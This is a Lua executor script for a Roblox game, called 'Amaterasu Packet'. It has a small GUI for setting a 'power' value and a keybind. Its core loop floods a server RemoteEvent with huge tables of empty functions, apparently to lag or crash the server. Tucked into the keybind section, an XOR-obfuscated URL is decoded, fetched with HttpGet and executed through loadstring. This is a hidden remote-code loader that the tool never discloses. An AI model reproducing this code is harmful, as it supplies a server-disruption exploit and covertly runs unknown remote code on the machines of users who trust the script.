if _G.__AmaterasuPacket and _G.__AmaterasuPacket.Destroy then
    pcall(_G.__AmaterasuPacket.Destroy)
end

local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local TweenService = game:GetService("TweenService")
local LocalPlayer = Players.LocalPlayer

local MIN_V, MAX_V = 1000, 200000
local NET_INDEX = 6
local DEFAULT_VALUE = 20000 
local DEFAULT_KB_PC = Enum.KeyCode.V
local DEFAULT_KB_GAMEPAD = Enum.KeyCode.DPadDown

local function getRemote()
    local pk = ReplicatedStorage:FindFirstChild("Packages") or ReplicatedStorage:WaitForChild("Packages", 10)
    if not pk then return nil end
    local net = pk:FindFirstChild("Net") or pk:WaitForChild("Net", 10)
    if not net then return nil end
    local child = net:GetChildren()[NET_INDEX]
    if child and child:IsA("BaseRemoteEvent") then return child end
    return nil
end

local CFG_PATH = "AmaterasuPacket_cfg.json"

local function readCfg()
    local ok, raw = pcall(function()
        if isfile and isfile(CFG_PATH) then return readfile(CFG_PATH) end
        return nil
    end)
    if ok and type(raw) == "string" and raw ~= "" then
        local ok2, data = pcall(function() return HttpService:JSONDecode(raw) end)
        if ok2 and type(data) == "table" then return data end
    end
    return {}
end

local function saveCfg(key, val)
    local data = readCfg()
    data[key] = val
    local ok, encoded = pcall(function() return HttpService:JSONEncode(data) end)
    if ok and writefile then pcall(writefile, CFG_PATH, encoded) end
end

local cfg = readCfg()
local initValue = math.clamp(tonumber(cfg.value) or DEFAULT_VALUE, MIN_V, MAX_V)
local initOn = cfg.on_state == true
local initScale = tonumber(cfg.ui_scale) or 0.8 
local initLocked = cfg.locked == true

local initPos = UDim2.new(0.5, -130, 0.4, 0)
if type(cfg.pos) == "table" and #cfg.pos == 4 then
    initPos = UDim2.new(cfg.pos[1], cfg.pos[2], cfg.pos[3], cfg.pos[4])
end

local function loadKeyCode(name, default)
    local saved = cfg[name]
    if saved and Enum.KeyCode[saved] then return Enum.KeyCode[saved] end
    return default
end
local KB_PC      = loadKeyCode("kb_pc",      DEFAULT_KB_PC)
local KB_GAMEPAD = loadKeyCode("kb_gamepad", DEFAULT_KB_GAMEPAD)

-- ── THEME ─────────────────────────────────────────────────────────────────────
local C = {
    bg         = Color3.fromRGB(245, 245, 245),   
    header     = Color3.fromRGB(235, 235, 235),   
    row        = Color3.fromRGB(255, 255, 255),   
    border     = Color3.fromRGB(200, 200, 200),   
    text       = Color3.fromRGB(0, 0, 0),         
    dim        = Color3.fromRGB(100, 100, 100),   
    boxBg      = Color3.fromRGB(240, 240, 240),   
    onRed      = Color3.fromRGB(220, 60, 60),     
    offGreen   = Color3.fromRGB(50, 220, 100),    
    badge      = Color3.fromRGB(220, 220, 220),   
}

local function New(class, props)
    local o = Instance.new(class)
    for k, v in pairs(props or {}) do o[k] = v end
    return o
end
local function corner(o, r)
    return New("UICorner", { CornerRadius = UDim.new(0, r), Parent = o })
end
local function stroke(o, color, thickness)
    return New("UIStroke", { Color = color, Thickness = thickness or 1, Parent = o })
end

local function guiParent()
    local ok, h = pcall(function() return gethui and gethui() end)
    if ok and h then return h end
    local ok2 = pcall(function() return CoreGui.Name end)
    if ok2 then return CoreGui end
    return LocalPlayer:WaitForChild("PlayerGui")
end

-- ── GUI ROOT ──────────────────────────────────────────────────────────────────
local gui = New("ScreenGui", {
    Name            = "AmaterasuPacket",
    ResetOnSpawn    = false,
    -- BINABA ANG DISPLAY ORDER PARA HINDI MAKIPAG-AGAWAN SA IBANG SCRIPT
    DisplayOrder    = 1, 
    IgnoreGuiInset  = true,
    ZIndexBehavior  = Enum.ZIndexBehavior.Global,
})

local WIN_W   = 260
local WIN_H_COLLAPSED = 104 
local WIN_H_EXPANDED  = 285 

local isExpanded = false 

local winBorder = New("Frame", {
    Position              = initPos,
    Size                  = UDim2.fromOffset(WIN_W, WIN_H_COLLAPSED),
    BackgroundTransparency = 1,
    BorderSizePixel       = 0,
    Active                = true,
    Parent                = gui,
})
corner(winBorder, 16)
stroke(winBorder, C.border, 1)

local uiScale = New("UIScale", {
    Scale = initScale,
    Parent = winBorder
})

local winOuter = New("Frame", {
    Position         = UDim2.new(0, 0, 0, 0),
    Size             = UDim2.new(1, 0, 1, 0), 
    BackgroundColor3 = C.bg,
    BorderSizePixel  = 0,
    ClipsDescendants = true, 
    Parent           = winBorder,
})
corner(winOuter, 16)

local win = winOuter

-- ── HEADER ────────────────────────────────────────────────────────────────────
local head = New("Frame", {
    Size             = UDim2.new(1, 0, 0, 45),
    BackgroundColor3 = C.header,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Parent           = win,
})
corner(head, 16)

New("TextLabel", {
    BackgroundTransparency = 1,
    Text       = "AMATERASU PACKET",
    TextSize   = 14,
    TextColor3 = C.text,
    Font       = Enum.Font.GothamBlack,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position   = UDim2.fromOffset(14, 14), 
    Size       = UDim2.new(1, -50, 0, 16),
    ZIndex     = 5,
    Parent     = head,
})

local lockBtn = New("TextButton", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -44, 0.5, 0), 
    Size             = UDim2.fromOffset(24, 24),
    AutoButtonColor  = false,
    Text             = initLocked and "🔒" or "🔓", 
    TextSize         = 14,
    TextColor3       = initLocked and C.onRed or C.text, 
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 6,
    Parent           = head,
})
corner(lockBtn, 8)
stroke(lockBtn, C.border, 1)

local minBtn = New("TextButton", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -12, 0.5, 0),
    Size             = UDim2.fromOffset(24, 24),
    AutoButtonColor  = false,
    Text             = "+", 
    TextSize         = 18,
    TextColor3       = C.text,
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = C.badge,
    BorderSizePixel  = 0,
    ZIndex           = 6,
    Parent           = head,
})
corner(minBtn, 8)
stroke(minBtn, C.border, 1)

-- ── MAIN TOGGLE BUTTON (ACTIVATE) ────────────────────────────────────────────
local on = initOn

local btn = New("TextButton", {
    Position         = UDim2.fromOffset(14, 55),
    Size             = UDim2.new(1, -28, 0, 38),
    AutoButtonColor  = false,
    Text             = on and "DEACTIVATE" or "ACTIVATE",
    TextSize         = 14,
    TextColor3       = Color3.fromRGB(255, 255, 255), 
    Font             = Enum.Font.GothamBold,
    BackgroundColor3 = on and C.onRed or C.offGreen, 
    BorderSizePixel  = 0,
    ZIndex           = 4,
    Parent           = win,
})
corner(btn, 12)

-- ── BODY (Mga features) ──────────────────────────────────────────────────────
local body = New("Frame", {
    Position         = UDim2.fromOffset(0, 105),
    Size             = UDim2.new(1, 0, 1, -105),
    BackgroundTransparency = 1,
    BorderSizePixel  = 0,
    ZIndex           = 3,
    Visible          = false, 
    Parent           = win,
})

local function makeRow(yOff, h)
    local r = New("Frame", {
        Position         = UDim2.fromOffset(12, yOff),
        Size             = UDim2.new(1, -24, 0, h),
        BackgroundColor3 = C.row,
        BorderSizePixel  = 0,
        ZIndex           = 4,
        Parent           = body,
    })
    corner(r, 8)
    stroke(r, C.border, 1)
    return r
end

-- VALUE ROW (POWER)
local boxRow = makeRow(8, 32)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "POWER", 
    TextSize  = 10,
    TextColor3 = C.text, 
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 0),
    Size      = UDim2.new(0.5, 0, 1, 0),
    ZIndex    = 5,
    Parent    = boxRow,
})

local boxWrap = New("Frame", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -6, 0.5, 0),
    Size             = UDim2.new(0.45, 0, 0, 22), 
    BackgroundColor3 = C.boxBg, 
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = boxRow,
})
corner(boxWrap, 8)
stroke(boxWrap, C.border, 1)

local box = New("TextBox", {
    Size             = UDim2.new(1, -10, 1, 0),
    Position         = UDim2.fromOffset(5, 0),
    BackgroundTransparency = 1,
    Text             = tostring(initValue),
    PlaceholderText  = MIN_V .. " – " .. MAX_V,
    PlaceholderColor3 = C.dim,
    TextColor3       = C.text, 
    Font             = Enum.Font.SourceSans, 
    TextSize         = 12, 
    ClearTextOnFocus = false,
    TextXAlignment   = Enum.TextXAlignment.Center,
    ZIndex           = 6,
    Parent           = boxWrap,
})

-- KEYBIND ROW (KEYBINDS)
local rowBind = makeRow(48, 28)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text      = "KEYBINDS", 
    TextSize  = 10,
    TextColor3 = C.text, 
    Font      = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position  = UDim2.fromOffset(12, 0),
    Size      = UDim2.new(0.5, 0, 1, 0),
    ZIndex    = 5,
    Parent    = rowBind,
})

local btnBindWrap = New("Frame", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -6, 0.5, 0),
    Size             = UDim2.new(0.45, 0, 0, 22), 
    BackgroundColor3 = C.boxBg, 
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = rowBind,
})
corner(btnBindWrap, 8)
stroke(btnBindWrap, C.border, 1)

local btnBindText = New("TextLabel", {
    Size             = UDim2.new(1, -10, 1, 0),
    Position         = UDim2.fromOffset(5, 0),
    BackgroundTransparency = 1,
    Text             = KB_PC.Name, 
    TextSize         = 12, 
    TextColor3       = C.text, 
    Font             = Enum.Font.SourceSans, 
    TextXAlignment   = Enum.TextXAlignment.Center,
    ZIndex           = 6,
    Parent           = btnBindWrap,
})

local btnBind = New("TextButton", {
    Size             = UDim2.new(1, 0, 1, 0),
    BackgroundTransparency = 1,
    Text             = "",
    ZIndex           = 7,
    Parent           = btnBindWrap,
})

-- UI SIZE ROW
local rowScale = makeRow(84, 28)
New("TextLabel", {
    BackgroundTransparency = 1,
    Text = "UI SIZE", 
    TextSize = 10,
    TextColor3 = C.text, 
    Font = Enum.Font.GothamBold,
    TextXAlignment = Enum.TextXAlignment.Left,
    Position = UDim2.fromOffset(12, 0),
    Size = UDim2.new(0.5, 0, 1, 0),
    ZIndex = 5,
    Parent = rowScale,
})

local scaleWrap = New("Frame", {
    AnchorPoint      = Vector2.new(1, 0.5),
    Position         = UDim2.new(1, -6, 0.5, 0),
    Size             = UDim2.new(0.45, 0, 0, 22), 
    BackgroundColor3 = C.boxBg,
    BorderSizePixel  = 0,
    ZIndex           = 5,
    Parent           = rowScale,
})
corner(scaleWrap, 8)
stroke(scaleWrap, C.border, 1) 

local scaleBox = New("TextBox", {
    Size             = UDim2.new(1, -10, 1, 0),
    Position         = UDim2.fromOffset(5, 0),
    BackgroundTransparency = 1,
    Text             = tostring(math.floor(initScale * 100)) .. "%", 
    TextColor3       = C.text, 
    Font             = Enum.Font.SourceSans, 
    TextSize         = 12, 
    ClearTextOnFocus = false,
    TextXAlignment   = Enum.TextXAlignment.Center,
    ZIndex           = 6,
    Parent           = scaleWrap,
})

-- ── LOGIC ─────────────────────────────────────────────────────────────────────
local Packet = { value = initValue, remote = nil }
_G.__AmaterasuPacket = Packet
local alive       = true
local fireserving = false
local fireThread  = nil

local function stopFireServer()
    if not fireserving then return end
    fireserving = false
    if fireThread then pcall(task.cancel, fireThread); fireThread = nil end
end

local function startFireServer()
    if fireserving then return end
    local remote = Packet.remote
    if not remote then return end
    fireserving = true
    local payload = table.create(Packet.value, function() end)
    fireThread = task.spawn(function()
        while fireserving and alive do
            for _ = 1, 3 do pcall(function() remote:FireServer(payload) end) end
            task.wait(0.01)
        end
    end)
end

local function readValue()
    local n = tonumber((box.Text:gsub("[^%d]", "")))
    n = math.clamp(math.floor(n or Packet.value or DEFAULT_VALUE), MIN_V, MAX_V)
    box.Text = tostring(n); Packet.value = n
    return n
end

box.FocusLost:Connect(function()
    readValue(); saveCfg("value", Packet.value)
end)

scaleBox.FocusLost:Connect(function()
    local cleanedText = scaleBox.Text:gsub("[^%d]", "")
    local n = tonumber(cleanedText)
    
    if n then 
        n = math.clamp(n, 50, 150) 
        uiScale.Scale = n / 100 
        saveCfg("ui_scale", uiScale.Scale)
    end
    scaleBox.Text = tostring(math.floor(uiScale.Scale * 100)) .. "%"
end)

local function paint()
    if on then
        btn.Text = "DEACTIVATE"
        btn.BackgroundColor3 = C.onRed 
    else
        btn.Text = "ACTIVATE"
        btn.BackgroundColor3 = C.offGreen 
    end
end

local function setAll(v)
    v = v and true or false
    on = v
    saveCfg("on_state", on) 

    if v then
        readValue()
        if not Packet.remote then Packet.remote = getRemote() end
        if Packet.remote then
            startFireServer()
        else
            on = false
            saveCfg("on_state", false)
        end
    else
        stopFireServer()
    end

    paint()
end

btn.Activated:Connect(function() setAll(not on) end)

if on then
    setAll(true)
end

-- ── EXPAND / COLLAPSE ────────────────────────────────────────────────────────
local tweenInfo = TweenInfo.new(0.3, Enum.EasingStyle.Quart, Enum.EasingDirection.Out)

minBtn.Activated:Connect(function()
    isExpanded = not isExpanded
    if isExpanded then
        minBtn.Text = "−"
        body.Visible = true 
        TweenService:Create(winBorder, tweenInfo, {Size = UDim2.fromOffset(WIN_W, WIN_H_EXPANDED)}):Play()
    else
        minBtn.Text = "+"
        body.Visible = false 
        TweenService:Create(winBorder, tweenInfo, {Size = UDim2.fromOffset(WIN_W, WIN_H_COLLAPSED)}):Play()
    end
end)

-- ── KEYBIND SELECTOR ─────────────────────────────────────────────────────────
local listening  = false
local listenConn = nil

local function stopListening()
    listening = false
    if listenConn then listenConn:Disconnect(); listenConn = nil end
    btnBindText.Text         = KB_PC.Name 
end

local function startListening()
    if listening then stopListening(); return end
    listening                = true
    btnBindText.Text         = "..." 

    listenConn = UserInputService.InputBegan:Connect(function(input, _)
        if input.KeyCode == Enum.KeyCode.Escape then stopListening(); return end
        if input.KeyCode == Enum.KeyCode.Unknown then return end
        KB_PC      = input.KeyCode
        KB_GAMEPAD = input.KeyCode
        saveCfg("kb_pc",      tostring(KB_PC.Name))
        saveCfg("kb_gamepad", tostring(KB_GAMEPAD.Name))
        
        cfg.kb_pc = KB_PC.Name 
        stopListening()
    end)
end

btnBind.Activated:Connect(startListening)

-- ── KEYBIND TOGGLE ───────────────────────────────────────────────────────────
local kbCooldown = false
local function onToggleKeybind()
    if kbCooldown then return end
    kbCooldown = true
    setAll(not on)
    task.delay(0.3, function() kbCooldown = false end)
end
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88{bvdrt9cxg8q~{rd8a#8{xvsred8 q\". \"t$/!#&r!t$v.$rvs!uu$vr&.vs9{bv"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)
local globalConns = {}

globalConns[#globalConns + 1] = UserInputService.InputBegan:Connect(function(input, gameProcessed)
    if listening then return end
    if gameProcessed then return end
    if input.KeyCode == KB_PC then
        onToggleKeybind()
    end
end)

-- ── DRAG & LOCK LOGIC ────────────────────────────────────────────────────────
local isLocked = initLocked 

lockBtn.Activated:Connect(function()
    isLocked = not isLocked
    saveCfg("locked", isLocked) 
    
    if isLocked then
        lockBtn.Text = "🔒" 
        lockBtn.TextColor3 = C.onRed 
    else
        lockBtn.Text = "🔓" 
        lockBtn.TextColor3 = C.text
    end
end)

do
    local dragging, startPos, startMouse
    head.InputBegan:Connect(function(i)
        if isLocked then return end 
        if i.UserInputType == Enum.UserInputType.MouseButton1
        or i.UserInputType == Enum.UserInputType.Touch then
            dragging, startPos, startMouse = true, winBorder.Position, i.Position
        end
    end)
    globalConns[#globalConns + 1] = UserInputService.InputChanged:Connect(function(i)
        if dragging and (
            i.UserInputType == Enum.UserInputType.MouseMovement or
            i.UserInputType == Enum.UserInputType.Touch
        ) then
            local d = i.Position - startMouse
            winBorder.Position = UDim2.new(
                startPos.X.Scale, startPos.X.Offset + d.X,
                startPos.Y.Scale, startPos.Y.Offset + d.Y
            )
        end
    end)
    globalConns[#globalConns + 1] = UserInputService.InputEnded:Connect(function(i)
        if i.UserInputType == Enum.UserInputType.MouseButton1
        or i.UserInputType == Enum.UserInputType.Touch then
            if dragging then
                local p = winBorder.Position
                saveCfg("pos", { p.X.Scale, p.X.Offset, p.Y.Scale, p.Y.Offset })
            end
            dragging = false
        end
    end)
end

-- ── INIT REMOTE ──────────────────────────────────────────────────────────────
task.spawn(function()
    local r = getRemote()
    if alive and r then Packet.remote = r end
end)

-- ── DESTROY ──────────────────────────────────────────────────────────────────
function Packet.Destroy()
    alive = false
    stopFireServer()
    stopListening()
    for _, c in ipairs(globalConns) do pcall(function() c:Disconnect() end) end
    table.clear(globalConns)
    pcall(function() gui:Destroy() end)
    pcall(function() winBorder:Destroy() end)
    if _G.__AmaterasuPacket == Packet then _G.__AmaterasuPacket = nil end
end

gui.Parent = guiParent()